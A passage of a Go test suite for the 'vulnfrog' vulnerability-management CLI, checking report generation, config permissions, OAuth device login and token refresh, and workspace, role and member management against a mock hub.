	// JSON bundle mode exposes every section.
	jsonPath := filepath.Join(t.TempDir(), "report.json")
	args = append([]string{"report", "--json", "--out", jsonPath}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Wrote report bundle")
	bundleRaw, err := os.ReadFile(jsonPath)
	if err != nil {
		t.Fatalf("read report bundle: %v", err)
	}
	if !json.Valid(bundleRaw) {
		t.Fatalf("report bundle is not valid JSON: %s", bundleRaw)
	}
	var bundle map[string]json.RawMessage
	if err := json.Unmarshal(bundleRaw, &bundle); err != nil {
		t.Fatalf("decode report bundle: %v", err)
	}
	for _, key := range []string{"generated_at", "health", "overview", "hosts", "attack_surface", "findings", "compliance", "runtime", "crypto"} {
		if _, ok := bundle[key]; !ok {
			t.Fatalf("report bundle missing key %q", key)
		}
	}

	// Compliance and runtime are best-effort: report must still render.
	partial := newTestHub(t)
	partial.failPaths = map[string]bool{
		"/api/v1/compliance/summary": true,
		"/api/v1/runtime/summary":    true,
		"/api/v1/crypto":             true,
	}
	h2 := newCLI(t)
	args = []string{"report", "--url", partial.url(), "--key", "test-key"}
	code, out, _ = h2.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Compliance summary was unavailable")
	requireContains(t, out, "Runtime summary was unavailable")
	requireContains(t, out, "Crypto posture was unavailable")
}

func TestSaveConfigFileTightensPermissions(t *testing.T) {
	t.Parallel()
	dir := filepath.Join(t.TempDir(), "nested", "vulnfrog")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	path := filepath.Join(dir, "config.yaml")
	if err := os.WriteFile(path, []byte("server_url: https://old.example\n"), 0o644); err != nil {
		t.Fatalf("seed config: %v", err)
	}
	if err := saveConfigFile(path, CLIConfig{ServerURL: "https://hub.example", APIKey: "key"}); err != nil {
		t.Fatalf("save config: %v", err)
	}
	fileInfo, err := os.Stat(path)
	if err != nil {
		t.Fatalf("stat config: %v", err)
	}
	if perm := fileInfo.Mode().Perm(); perm != 0o600 {
		t.Fatalf("config permissions = %o, want 600", perm)
	}
	dirInfo, err := os.Stat(dir)
	if err != nil {
		t.Fatalf("stat dir: %v", err)
	}
	if perm := dirInfo.Mode().Perm(); perm != 0o700 {
		t.Fatalf("config directory permissions = %o, want 700", perm)
	}
}

func TestClassifyIPZones(t *testing.T) {
	t.Parallel()
	cases := []struct {
		raw  string
		zone string
		cidr string
	}{
		{"100.64.0.5", "mesh", "100.64.0.0/10"},
		{"172.17.0.1", "docker", ""},
		{"172.20.1.5", "lan", "172.20.1.0/24"},
		{"fd12:3456:789a:1::5", "lan", "fd12:3456:789a:1::/64"},
		{"", "unknown", ""},
		{"not-an-ip", "unknown", ""},
		{"0.0.0.0", "unknown", ""},
		{"::ffff:10.0.1.5", "lan", "10.0.1.0/24"},
	}
	for _, tc := range cases {
		got := classifyIP(tc.raw)
		if string(got.Zone) != tc.zone {
			t.Errorf("classifyIP(%q).Zone = %q, want %q", tc.raw, got.Zone, tc.zone)
		}
		if tc.cidr != "" && got.CIDR != tc.cidr {
			t.Errorf("classifyIP(%q).CIDR = %q, want %q", tc.raw, got.CIDR, tc.cidr)
		}
	}
}

func TestResolveHostIDDuplicateHostname(t *testing.T) {
	t.Parallel()
	hub := newTestHub(t)
	dup := hub.hosts[0]
	dup.Hostname = "dup-host"
	dup.ID = "hst_dup1"
	other := dup
	other.ID = "hst_dup2"
	hub.hosts = append(hub.hosts, dup, other)

	c := newHubClient(hub.url(), "test-key", nil)
	_, err := c.ResolveHostID(context.Background(), "dup-host")
	if err == nil {
		t.Fatal("ResolveHostID accepted a duplicated exact hostname")
	}
	if !strings.Contains(strings.ToLower(err.Error()), "ambiguous") {
		t.Fatalf("ResolveHostID error = %v, want ambiguity", err)
	}
}

func TestMCPConfigSnippetsEscapeSpecialChars(t *testing.T) {
	h := newCLI(t)
	key := "vfk_a\"b$c\\d`e f"
	url := "https://hub.example/base?x=1&y=\"z\"&p=a$b\\c`d e"
	mcpURL := strings.TrimRight(url, "/") + "/mcp"

	code, out, _ := h.run("mcp-config", "--client", "claude", "--url", url, "--key", key, "--auth", "api-key")
	requireCode(t, code, 0)
	requireContains(t, out, "$VULNFROG_API_KEY")
	requireNotContains(t, out, key)
	requireNotContains(t, out, "Bearer vfk_")
	requireContains(t, out, "Authorization: Bearer $VULNFROG_API_KEY")

	for _, client := range []string{"opencode", "antigravity", "pi"} {
		code, out, _ = h.run("mcp-config", "--client", client, "--url", url, "--key", key, "--auth", "api-key", "--json")
		requireCode(t, code, 0)
		requireValidJSON(t, out)
		var mcpOut struct {
			Snippet string `json:"snippet"`
		}
		if err := json.Unmarshal([]byte(out), &mcpOut); err != nil {
			t.Fatalf("decode %s mcp json: %v", client, err)
		}
		var snippet map[string]any
		if err := json.Unmarshal([]byte(mcpOut.Snippet), &snippet); err != nil {
			t.Fatalf("%s snippet is not valid JSON: %v\n%s", client, err, mcpOut.Snippet)
		}
		var headers map[string]any
		if client == "opencode" {
			mcp, _ := snippet["mcp"].(map[string]any)
			server, _ := mcp["vulnfrog"].(map[string]any)
			if server["url"] != mcpURL {
				t.Fatalf("%s snippet url = %v, want %q", client, server["url"], mcpURL)
			}
			headers, _ = server["headers"].(map[string]any)
		} else {
			servers, _ := snippet["mcpServers"].(map[string]any)
			server, _ := servers["vulnfrog"].(map[string]any)
			gotURL, _ := server["serverUrl"].(string)
			if gotURL == "" {
				gotURL, _ = server["url"].(string)
			}
			if gotURL != mcpURL {
				t.Fatalf("%s snippet url = %v, want %q", client, gotURL, mcpURL)
			}
			headers, _ = server["headers"].(map[string]any)
		}
		if got, _ := headers["Authorization"].(string); got != "Bearer "+key {
			t.Fatalf("%s Authorization = %q, want the configured key embedded", client, got)
		}
	}
}

func TestMCPConfigWarnsOnBrokenConfig(t *testing.T) {
	h := newCLI(t)
	if err := os.WriteFile(h.configPath, []byte("server_url: [broken\n"), 0o600); err != nil {
		t.Fatalf("write broken config: %v", err)
	}
	code, out, errOut := h.run("mcp-config", "--client", "claude")
	requireCode(t, code, 0)
	requireContains(t, errOut, "warning")
	requireContains(t, out, "https://vulnfrog.example.com/mcp")
}

func TestComplianceZeroSLADueAt(t *testing.T) {
	hub := newTestHub(t)
	hub.compliance.SLAItems[0].SLADueAt = time.Time{}
	h := newCLI(t)
	code, out, _ := h.run("compliance", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 0)
	requireContains(t, out, "POAM-2024-001")
	requireNotContains(t, out, "OVERDUE")
}

func TestComplianceInsufficientEvidenceSurfacing(t *testing.T) {
	hub := newTestHub(t)
	hub.compliance.AssessmentStatus = models.AssessmentStatusInsufficientEvidence
	hub.compliance.ObservedHosts = 0
	hub.compliance.CoveragePercent = 0
	hub.compliance.UnknownControls = 19
	hub.compliance.ReadinessScore = 0
	hub.compliance.ControlPassRate = 0
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"compliance"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "insufficient_evidence")
	requireContains(t, out, "0/3 (0.0%)")

	code, out, _ = h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "0/3 hosts observed, insufficient evidence")

	code, out, _ = h.run(append([]string{"report"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "0% · insufficient evidence")
}

func TestEnrollListUsedWithoutHost(t *testing.T) {
	hub := newTestHub(t)
	hub.tokens = []models.EnrollmentToken{{
		ID: "enr_orphan", WorkspaceID: models.DefaultWorkspaceID, Label: "orphan",
		TokenPrefix: "vfe_orphan", ExpiresAt: time.Now().UTC().Add(time.Hour),
		UsedAt: ptrTime(time.Now().UTC().Add(-time.Minute)),
	}}
	h := newCLI(t)
	code, out, _ := h.run("enroll", "list", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 0)
	requireContains(t, out, "used")
	requireNotContains(t, out, "active")
}

func TestFIMHidesVerifiedAndShowsMissing(t *testing.T) {
	hub := newTestHub(t)
	hub.fim.Entries = append(hub.fim.Entries, models.FIMFileStatus{
		HostID: "hst_api1", Hostname: "prod-api-1", Path: "/etc/missing.conf", Exists: false,
	})
	hub.fim.Summary.MonitoredFiles = len(hub.fim.Entries)

	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}
	code, out, _ := h.run(append([]string{"fim"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "/etc/ld.so.preload")
	requireContains(t, out, "/etc/missing.conf")
	requireContains(t, out, "missing")
	requireNotContains(t, out, "/etc/shadow")

	empty := newTestHub(t)
	empty.fim.Entries = nil
	empty.fim.Summary.MonitoredFiles = 4
	h2 := newCLI(t)
	code, out, _ = h2.run("fim", "--url", empty.url(), "--key", "test-key")
	requireCode(t, code, 0)
	requireContains(t, out, "No per-file FIM entries returned")
	requireNotContains(t, out, "All monitored files verified")
}

func TestReportEmptyFleet(t *testing.T) {
	hub := newTestHub(t)
	hub.hosts = nil
	hub.overview = models.FleetOverview{}
	hub.surface = nil
	hub.findings = nil
	hub.compliance = models.ComplianceSummary{}
	hub.runtime = models.RuntimeSummaryResponse{}
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, errOut := h.run(append([]string{"report"}, base...)...)
	requireCode(t, code, 0)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}
	if !strings.HasPrefix(out, "<!DOCTYPE html>") {
		t.Fatalf("empty-fleet report does not start with <!DOCTYPE html>")
	}
	requireContains(t, out, "No hosts enrolled.")
	requireContains(t, out, "No open findings.")

	path := filepath.Join(t.TempDir(), "report.html")
	code, _, _ = h.run(append([]string{"report", "--out", path}, base...)...)
	requireCode(t, code, 0)
	info, err := os.Stat(path)
	if err != nil {
		t.Fatalf("stat report: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Fatalf("report permissions = %o, want 600", perm)
	}
}

func TestReportTemplateCaseInsensitiveFamilyStatus(t *testing.T) {
	t.Parallel()
	tmpl, err := reportParseTemplate()
	if err != nil {
		t.Fatalf("parse report template: %v", err)
	}
	data := reportHTMLData{
		HasCompliance: true,
		Families: []models.ComplianceControlFamilySummary{
			{Family: "AC", Name: "Access Control", Status: "PASS"},
			{Family: "SC", Name: "System and Communications Protection", Status: "Warn"},
			{Family: "SI", Name: "System and Information Integrity", Status: "unknown"},
			{Family: "CM", Name: "Configuration Management", Status: "not_applicable"},
		},
		FindingsNote: "0 open",
	}
	var buf bytes.Buffer
	if err := tmpl.Execute(&buf, data); err != nil {
		t.Fatalf("render report: %v", err)
	}
	html := buf.String()
	requireContains(t, html, `class="badge ok">PASS`)
	requireContains(t, html, `class="badge warn">Warn`)
	requireContains(t, html, `class="badge neutral">unknown`)
	requireContains(t, html, `class="badge neutral">not_applicable`)
}

func TestReportFindingsCapAnnotation(t *testing.T) {
	t.Parallel()
	findings := make([]models.Finding, reportFindingLimit)
	for i := range findings {
		findings[i] = models.Finding{Severity: models.SeverityLow, Title: "finding"}
	}
	data := reportBuildData(
		HealthResponse{},
		models.FleetOverview{FindingCounts: models.SeverityCounts{Critical: 1, High: 99, Medium: 300, Low: 200}},
		nil, nil, findings, nil, nil, nil, time.Now().UTC(),
	)
	requireContains(t, data.FindingsNote, "showing 500 of 600 open")
}

func TestUsageValidation(t *testing.T) {
	h := newCLI(t)

	for _, tc := range []struct {
		name string
		args []string
	}{
		{"compliance bogus", []string{"compliance", "bogus"}},
		{"enroll bogus", []string{"enroll", "bogus"}},
		{"enroll empty ttl", []string{"enroll", "create", "--ttl", ""}},
		{"suppress positional and flag", []string{"suppress", "fp-1", "--fingerprint", "fp-1", "--reason", "x"}},
		{"unsuppress empty", []string{"unsuppress", ""}},
		{"triage port range", []string{"triage", "--port", "-5"}},
		{"findings limit zero", []string{"findings", "--limit", "0"}},
	} {
		code, _, _ := h.run(tc.args...)
		if code != 2 {
			t.Errorf("%s exit code = %d, want 2", tc.name, code)
		}
	}
}

func TestLoginRequiresURL(t *testing.T) {
	h := newCLI(t)
	code, _, errOut := h.run("login")
	requireCode(t, code, 2)
	requireContains(t, errOut, "vulnfrog login <server-url>")
}

func TestDeviceFlowLogin(t *testing.T) {
	hub := newTestHub(t)
	hub.device = DeviceAuthResponse{
		DeviceCode:              "dev_123",
		UserCode:                "ABCD-EFGH",
		VerificationURI:         "https://hub.example/device",
		VerificationURIComplete: "https://hub.example/device?code=ABCD-EFGH",
		ExpiresIn:               90,
		Interval:                1,
	}
	hub.devicePending = 2
	hub.deviceTokens = OAuthTokenResponse{
		AccessToken: "at_login", RefreshToken: "rt_login", TokenType: "Bearer", ExpiresIn: 3600,
	}

	h := newCLI(t)
	h.app.sleep = func(time.Duration) {}
	code, out, errOut := h.run("login", hub.url())
	requireCode(t, code, 0)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}
	requireContains(t, out, "Open https://hub.example/device?code=ABCD-EFGH")
	requireContains(t, out, "vulnfrog server auth approve ABCD-EFGH")
	requireContains(t, out, "Saved credentials to")

	polls := hub.requestsFor("/oauth/token")
	if len(polls) != 3 {
		t.Fatalf("device polls = %d, want 3 (2 pending + success)", len(polls))
	}

	info, err := os.Stat(h.configPath)
	if err != nil {
		t.Fatalf("stat config: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Fatalf("config permissions = %o, want 600", perm)
	}
	saved, err := loadConfigFile(h.configPath)
	if err != nil {
		t.Fatalf("load config: %v", err)
	}
	if saved.ServerURL != hub.url() || saved.AccessToken != "at_login" || saved.RefreshToken != "rt_login" {
		t.Fatalf("saved config = %+v", saved)
	}
	if strings.TrimSpace(saved.TokenExpiresAt) == "" {
		t.Fatal("token_expires_at was not persisted")
	}
}

func TestDeviceFlowLoginJSONKeepsStdoutClean(t *testing.T) {
	hub := newTestHub(t)
	hub.device = DeviceAuthResponse{
		DeviceCode:              "dev_json",
		UserCode:                "JSON-1234",
		VerificationURI:         "https://hub.example/device",
		VerificationURIComplete: "https://hub.example/device?code=JSON-1234",
		ExpiresIn:               90,
		Interval:                1,
	}
	hub.deviceTokens = OAuthTokenResponse{
		AccessToken: "at_json", RefreshToken: "rt_json", TokenType: "Bearer", ExpiresIn: 3600,
	}

	h := newCLI(t)
	h.app.sleep = func(time.Duration) {}
	code, out, errOut := h.run("login", hub.url(), "--json")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireNotContains(t, out, "Open ")
	requireNotContains(t, out, "vulnfrog server auth approve")
	requireContains(t, errOut, "Open ")
	requireContains(t, errOut, "vulnfrog server auth approve JSON-1234")

	var loginOut struct {
		OK        bool   `json:"ok"`
		ServerURL string `json:"server_url"`
	}
	if err := json.Unmarshal([]byte(strings.TrimSpace(out)), &loginOut); err != nil {
		t.Fatalf("decode login json: %v", err)
	}
	if !loginOut.OK || loginOut.ServerURL != hub.url() {
		t.Fatalf("login json = %+v", loginOut)
	}

	saved, err := loadConfigFile(h.configPath)
	if err != nil {
		t.Fatalf("load config: %v", err)
	}
	if saved.AccessToken != "at_json" || saved.RefreshToken != "rt_json" {
		t.Fatalf("saved config = %+v", saved)
	}
}

func TestLoginScopeFlags(t *testing.T) {
	hub := newTestHub(t)
	hub.device = DeviceAuthResponse{
		DeviceCode: "dev_scope", UserCode: "SCOPE-1", VerificationURI: "https://hub.example/device",
		ExpiresIn: 90, Interval: 1,
	}
	hub.deviceTokens = OAuthTokenResponse{AccessToken: "at_scope", RefreshToken: "rt_scope", TokenType: "Bearer", ExpiresIn: 3600}

	h := newCLI(t)
	h.app.sleep = func(time.Duration) {}

	lastScope := func() string {
		t.Helper()
		reqs := hub.requestsFor("/oauth/device")
		if len(reqs) == 0 {
			t.Fatal("no device authorization request recorded")
		}
		var body struct {
			Scope string `json:"scope"`
		}
		if err := json.Unmarshal(reqs[len(reqs)-1].Body, &body); err != nil {
			t.Fatalf("decode device request: %v", err)
		}
		return body.Scope
	}

	code, _, errOut := h.run("login", hub.url(), "--read-only")
	requireCode(t, code, 0)
	if scope := lastScope(); scope != "read" {
		t.Fatalf("--read-only scope = %q, want read", scope)
	}

	code, _, errOut = h.run("login", hub.url(), "--scope", "read write")
	requireCode(t, code, 0)
	if scope := lastScope(); scope != "read write" {
		t.Fatalf("--scope scope = %q, want %q", scope, "read write")
	}

	code, _, errOut = h.run("login", hub.url(), "--read-only", "--scope", "write")
	requireCode(t, code, 2)
	requireContains(t, errOut, "cannot combine --read-only with --scope")

	code, _, errOut = h.run("login", hub.url(), "--scope", "")
	requireCode(t, code, 2)
	requireContains(t, errOut, "--scope must not be empty")
}

func TestAutomaticTokenRefreshPersistsRotatedTokens(t *testing.T) {
	hub := newTestHub(t)
	hub.refreshTokens = OAuthTokenResponse{AccessToken: "at_new", RefreshToken: "rt_new", ExpiresIn: 3600}

	h := newCLI(t)
	expires := time.Now().UTC().Add(30 * time.Second).Format(time.RFC3339)
	if err := saveConfigFile(h.configPath, CLIConfig{
		ServerURL: hub.url(), AccessToken: "at_old", RefreshToken: "rt_old",
		TokenExpiresAt: expires, Workspace: "ws_alpha",
	}); err != nil {
		t.Fatalf("seed config: %v", err)
	}

	code, _, errOut := h.run("status")
	requireCode(t, code, 0)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}

	tokenReqs := hub.requestsFor("/oauth/token")
	if len(tokenReqs) != 1 {
		t.Fatalf("refresh requests = %d, want 1", len(tokenReqs))
	}
	var refreshBody struct {
		GrantType    string `json:"grant_type"`
		RefreshToken string `json:"refresh_token"`
	}
	if err := json.Unmarshal(tokenReqs[0].Body, &refreshBody); err != nil {
		t.Fatalf("decode refresh body: %v", err)
	}
	if refreshBody.GrantType != "refresh_token" || refreshBody.RefreshToken != "rt_old" {
		t.Fatalf("refresh body = %+v", refreshBody)
	}

	overview := hub.requestsFor("/api/v1/overview")
	if len(overview) != 1 {
		t.Fatalf("overview requests = %d, want 1", len(overview))
	}
	if overview[0].Auth != "Bearer at_new" {
		t.Fatalf("overview auth = %q, want Bearer at_new", overview[0].Auth)
	}
	if overview[0].Workspace != "ws_alpha" {
		t.Fatalf("X-Workspace-ID = %q, want ws_alpha", overview[0].Workspace)
	}

	saved, err := loadConfigFile(h.configPath)
	if err != nil {
		t.Fatalf("load config: %v", err)
	}
	if saved.AccessToken != "at_new" || saved.RefreshToken != "rt_new" {
		t.Fatalf("rotated tokens not persisted: %+v", saved)
	}
	if saved.Workspace != "ws_alpha" || saved.ServerURL != hub.url() {
		t.Fatalf("config lost fields during refresh: %+v", saved)
	}
}

func TestUnauthorizedRetryRefreshesTransparently(t *testing.T) {
	hub := newTestHub(t)
	hub.overviewUnauthorized = 1
	hub.refreshTokens = OAuthTokenResponse{AccessToken: "at_new", RefreshToken: "rt_new", ExpiresIn: 3600}

	h := newCLI(t)
	expires := time.Now().UTC().Add(24 * time.Hour).Format(time.RFC3339)
	if err := saveConfigFile(h.configPath, CLIConfig{
		ServerURL: hub.url(), AccessToken: "at_old", RefreshToken: "rt_old", TokenExpiresAt: expires,
	}); err != nil {
		t.Fatalf("seed config: %v", err)
	}

	code, out, errOut := h.run("status", "--json")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}

	tokenReqs := hub.requestsFor("/oauth/token")
	if len(tokenReqs) != 1 {
		t.Fatalf("refresh requests = %d, want 1", len(tokenReqs))
	}
	var refreshBody struct {
		GrantType    string `json:"grant_type"`
		RefreshToken string `json:"refresh_token"`
	}
	if err := json.Unmarshal(tokenReqs[0].Body, &refreshBody); err != nil {
		t.Fatalf("decode refresh body: %v", err)
	}
	if refreshBody.GrantType != "refresh_token" || refreshBody.RefreshToken != "rt_old" {
		t.Fatalf("refresh body = %+v", refreshBody)
	}

	overview := hub.requestsFor("/api/v1/overview")
	if len(overview) != 2 {
		t.Fatalf("overview requests = %d, want 2 (401 then retry)", len(overview))
	}
	if overview[0].Auth != "Bearer at_old" {
		t.Fatalf("first overview auth = %q, want Bearer at_old", overview[0].Auth)
	}
	if overview[1].Auth != "Bearer at_new" {
		t.Fatalf("retried overview auth = %q, want Bearer at_new", overview[1].Auth)
	}

	saved, err := loadConfigFile(h.configPath)
	if err != nil {
		t.Fatalf("load config: %v", err)
	}
	if saved.AccessToken != "at_new" || saved.RefreshToken != "rt_new" {
		t.Fatalf("rotated tokens not persisted: %+v", saved)
	}
}

func TestLogoutRevokesAndClearsTokens(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	if err := saveConfigFile(h.configPath, CLIConfig{
		ServerURL: hub.url(), AccessToken: "at_1", RefreshToken: "rt_1",
		TokenExpiresAt: time.Now().Add(time.Hour).UTC().Format(time.RFC3339), Workspace: "ws_a",
	}); err != nil {
		t.Fatalf("seed config: %v", err)
	}

	code, out, _ := h.run("logout")
	requireCode(t, code, 0)
	requireContains(t, out, "Logged out")

	revokes := hub.requestsFor("/oauth/revoke")
	if len(revokes) != 2 {
		t.Fatalf("revoke requests = %d, want 2 (refresh + access)", len(revokes))
	}
	got := map[string]bool{}
	for _, req := range revokes {
		var body struct {
			Token string `json:"token"`
		}
		if err := json.Unmarshal(req.Body, &body); err != nil {
			t.Fatalf("decode revoke body: %v", err)
		}
		got[body.Token] = true
	}
	if !got["rt_1"] || !got["at_1"] {
		t.Fatalf("revoked tokens = %v, want rt_1 and at_1", got)
	}

	saved, err := loadConfigFile(h.configPath)
	if err != nil {
		t.Fatalf("load config: %v", err)
	}
	if saved.APIKey != "" || saved.AccessToken != "" || saved.RefreshToken != "" || saved.TokenExpiresAt != "" {
		t.Fatalf("credentials not cleared: %+v", saved)
	}
	if saved.ServerURL != hub.url() || saved.Workspace != "ws_a" {
		t.Fatalf("logout clobbered hub/workspace: %+v", saved)
	}
}

func TestJoinParsesInviteURL(t *testing.T) {
	hub := newTestHub(t)
	hub.acceptedInvite = AcceptInviteResponse{
		UserID: "usr_9", Email: "new@example.com", Role: "member",
		Workspace: models.Workspace{ID: "ws_alpha", Name: "Alpha"},
	}
	h := newCLI(t)

	code, out, _ := h.run("join", hub.url()+"/invite/vfi_abc", "--password", "supersecret")
	requireCode(t, code, 0)
	requireContains(t, out, "Joined workspace Alpha as member")
	requireContains(t, out, "new@example.com")
	requireContains(t, out, "vulnfrog login "+hub.url())

	var body struct {
		Token    string `json:"token"`
		Password string `json:"password"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/invites/accept"), &body); err != nil {
		t.Fatalf("decode accept body: %v", err)
	}
	if body.Token != "vfi_abc" || body.Password != "supersecret" {
		t.Fatalf("accept body = %+v", body)
	}

	code, _, _ = h.run("join", "vfi_raw", "--url", hub.url(), "--password", "pw")
	requireCode(t, code, 0)
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/invites/accept"), &body); err != nil {
		t.Fatalf("decode accept body: %v", err)
	}
	if body.Token != "vfi_raw" {
		t.Fatalf("raw token = %q, want vfi_raw", body.Token)
	}
}

func TestWorkspaceCommands(t *testing.T) {
	hub := newTestHub(t)
	hub.workspaces = []models.WorkspaceSummary{
		{ID: "ws_alpha", Name: "Alpha", RoleName: "owner", HostCount: 2},
		{ID: "ws_beta", Name: "Beta", RoleName: "member", HostCount: 1},
		{ID: "ws_gamma", Name: "Gamma", RoleName: "member", HostCount: 0},
	}
	hub.createdWS = models.Workspace{ID: "ws_gamma", Name: "Gamma"}

	h := newCLI(t)
	if err := saveConfigFile(h.configPath, CLIConfig{ServerURL: hub.url(), APIKey: "key", Workspace: "ws_alpha"}); err != nil {
		t.Fatalf("seed config: %v", err)
	}

	code, out, _ := h.run("workspace", "list")
	requireCode(t, code, 0)
	requireContains(t, out, "Alpha")
	requireContains(t, out, "owner")
	requireContains(t, out, "Beta")
	requireContains(t, out, "*")

	code, out, _ = h.run("workspace", "create", "Gamma")
	requireCode(t, code, 0)
	requireContains(t, out, "Created workspace Gamma (ws_gamma)")
	var createBody struct {
		Name string `json:"name"`
		Slug string `json:"slug"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/workspaces"), &createBody); err != nil {
		t.Fatalf("decode create body: %v", err)
	}
	if createBody.Name != "Gamma" || createBody.Slug != "gamma" {
		t.Fatalf("create body = %+v", createBody)
	}

	code, out, _ = h.run("workspace", "use", "Beta")
	requireCode(t, code, 0)
	requireContains(t, out, "Active workspace set to Beta (ws_beta)")
	saved, err := loadConfigFile(h.configPath)
	if err != nil {
		t.Fatalf("load config: %v", err)
	}
	if saved.Workspace != "ws_beta" {
		t.Fatalf("saved workspace = %q, want ws_beta", saved.Workspace)
	}

	code, out, _ = h.run("workspace", "delete", "Gamma")
	requireCode(t, code, 0)
	requireContains(t, out, "Deleted workspace Gamma (ws_gamma)")
	if len(hub.requestsFor("/api/v1/workspaces/ws_gamma")) != 1 {
		t.Fatalf("delete workspace request missing")
	}
}

func TestWorkspaceHeaderFromFlag(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	code, _, _ := h.run("status", "--url", hub.url(), "--key", "key", "--workspace", "ws_x")
	requireCode(t, code, 0)
	overview := hub.requestsFor("/api/v1/overview")
	if len(overview) != 1 {
		t.Fatalf("overview requests = %d, want 1", len(overview))
	}
	if overview[0].Workspace != "ws_x" {
		t.Fatalf("X-Workspace-ID = %q, want ws_x", overview[0].Workspace)
	}
}

func TestRoleCommands(t *testing.T) {
	hub := newTestHub(t)
	hub.roles = []models.WorkspaceRole{
		{ID: "rol_owner", Name: "owner", IsSystem: true, Permissions: []string{"hosts:read"}, Description: "Full control"},
		{ID: "rol_aud", Name: "auditor", Permissions: []string{"findings:read"}, Description: "Read only"},
	}
	hub.createdRole = models.WorkspaceRole{ID: "rol_new", Name: "analyst", Permissions: []string{"findings:read", "hosts:read"}}
	hub.updatedRole = models.WorkspaceRole{ID: "rol_aud", Name: "auditor", Permissions: []string{"hosts:read"}}

	h := newCLI(t)
	if err := saveConfigFile(h.configPath, CLIConfig{ServerURL: hub.url(), APIKey: "key"}); err != nil {
		t.Fatalf("seed config: %v", err)
	}

	code, out, _ := h.run("role", "list")
	requireCode(t, code, 0)
	requireContains(t, out, "rol_owner")
	requireContains(t, out, "system")
	requireContains(t, out, "auditor")

	code, out, _ = h.run("role", "create", "--name", "analyst", "--permissions", "hosts:read,findings:read", "--description", "Triage")
	requireCode(t, code, 0)
	requireContains(t, out, "Created role analyst")
	var createBody struct {
		Name        string   `json:"name"`
		Description string   `json:"description"`
		Permissions []string `json:"permissions"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/roles"), &createBody); err != nil {
		t.Fatalf("decode create role body: %v", err)
	}
	if createBody.Name != "analyst" || len(createBody.Permissions) != 2 {
		t.Fatalf("create role body = %+v", createBody)
	}

	code, out, _ = h.run("role", "update", "auditor", "--permissions", "hosts:read")
	requireCode(t, code, 0)
	requireContains(t, out, "Updated role auditor")
	patches := hub.requestsFor("/api/v1/roles/rol_aud")
	if len(patches) != 1 || patches[0].Method != http.MethodPatch {
		t.Fatalf("role patch requests = %d", len(patches))
	}
	var patchBody struct {
		Permissions []string `json:"permissions"`
	}
	if err := json.Unmarshal(patches[0].Body, &patchBody); err != nil {
		t.Fatalf("decode patch body: %v", err)
	}
	if len(patchBody.Permissions) != 1 || patchBody.Permissions[0] != "hosts:read" {
		t.Fatalf("patch body = %+v", patchBody)
	}

	code, out, _ = h.run("role", "delete", "auditor")
	requireCode(t, code, 0)
	requireContains(t, out, "Deleted role auditor")
}

func TestMemberCommands(t *testing.T) {
	hub := newTestHub(t)
	hub.members = []models.WorkspaceMember{
		{UserID: "usr_1", Email: "admin@example.com", RoleName: "owner", Permissions: []string{"hosts:read"}},
		{UserID: "usr_2", Email: "dev@example.com", RoleName: "member"},
	}
	hub.updatedMember = models.WorkspaceMember{UserID: "usr_2", Email: "dev@example.com", RoleName: "viewer"}

	h := newCLI(t)
	if err := saveConfigFile(h.configPath, CLIConfig{ServerURL: hub.url(), APIKey: "key"}); err != nil {
		t.Fatalf("seed config: %v", err)
	}

	code, out, _ := h.run("member", "list")
	requireCode(t, code, 0)
	requireContains(t, out, "admin@example.com")
	requireContains(t, out, "usr_2")

	code, out, _ = h.run("member", "set-role", "dev@example.com", "viewer")
	requireCode(t, code, 0)
	requireContains(t, out, "Set dev@example.com to role viewer")
	patches := hub.requestsFor("/api/v1/members/usr_2")
	if len(patches) != 1 || patches[0].Method != http.MethodPatch {
		t.Fatalf("member patch requests = %d", len(patches))
	}
	var patchBody struct {
		RoleName string `json:"role_name"`
		RoleID   string `json:"role_id"`
	}
	if err := json.Unmarshal(patches[0].Body, &patchBody); err != nil {
		t.Fatalf("decode member patch: %v", err)
	}
	if patchBody.RoleName != "viewer" || patchBody.RoleID != "" {
		t.Fatalf("member patch body = %+v", patchBody)
	}

	code, out, _ = h.run("member", "remove", "dev@example.com")
	requireCode(t, code, 0)
	requireContains(t, out, "Removed member dev@example.com")
	deletes := hub.requestsFor("/api/v1/members/usr_2")
	if len(deletes) != 2 || deletes[1].Method != http.MethodDelete {
		t.Fatalf("member delete requests = %d", len(deletes))
	}
}

func TestInviteCommands(t *testing.T) {
	hub := newTestHub(t)
	now := time.Now().UTC()
	hub.invites = []models.WorkspaceInvite{
		{ID: "inv_1", Email: "a@example.com", RoleName: "member", TokenPrefix: "vfi_ab", ExpiresAt: now.Add(time.Hour)},
		{ID: "inv_2", Email: "b@example.com", RoleName: "viewer", TokenPrefix: "vfi_cd", ExpiresAt: now.Add(-time.Hour)},
